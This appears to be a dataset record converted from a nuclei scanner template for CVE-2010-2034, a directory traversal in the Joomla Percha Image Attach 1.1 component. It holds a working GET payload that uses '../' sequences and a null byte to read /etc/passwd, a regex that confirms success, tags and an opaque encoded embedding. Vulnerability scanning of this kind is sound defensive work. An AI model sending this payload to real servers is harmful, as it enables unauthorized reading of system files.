# Slot: b1edd8b3c11dca01
## Domain
security/nuclei/high

## Invariant
Joomla! Component Percha Image Attach 1.1 - Directory Traversal

## Context
tags: cve2010, cve, edb, packetstorm, joomla, lfi, percha, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2010/CVE-2010-2034.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php?option=com_perchaimageattach&controller=../../../../../../../../../../etc/passwd%00']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
5u/8BxP1CAgD/wrzGQIOCQAbCwAE+Ar58BL68AHQC/L/AgQP9gD8BQoI6f336/gCBgQG+vYVAf4LCgABDQzOLgcP+/nwDfj8+BgQCwIK/vf7AhMNCxL/DQ759vcYCOUK+e/zf+MCBfcKCQH3BQAS+RXk/Oj/+gAIA/sU+gkECxYSIQAVAwsBBQD7+vv39ALz/Rv4DP7x/hD9Efb9AAv8DAbk+ib/0/YFDAj3Dgfn+AbrH/r/A/nxDwL26+UA/Or7/QQE+/L4/uojEPYU5vAA7/T/8/sOAO0E7BMaFvzt/o0H9gDk4g0B+fkP//bd9gwO/PMFAPbk+xQIORTyCCQnCOj38vwLBQv+DAnjA+8B/BD4//rxDRLwFgP09gsFFfn6A/r9EPb4JAYOBw7wBwIP8gABBPUHB/oU/f/y9PsJ/aYHEQbxDf3p8f7+Afj6+Q4W/w3r8g8/B+QI7fn4++oBFAIVEP4A+vDxG/0HA+wP9Aj7DgT28gr/+/Dy/BD1BA4B

## Metadata
- source: marked
- severity: high
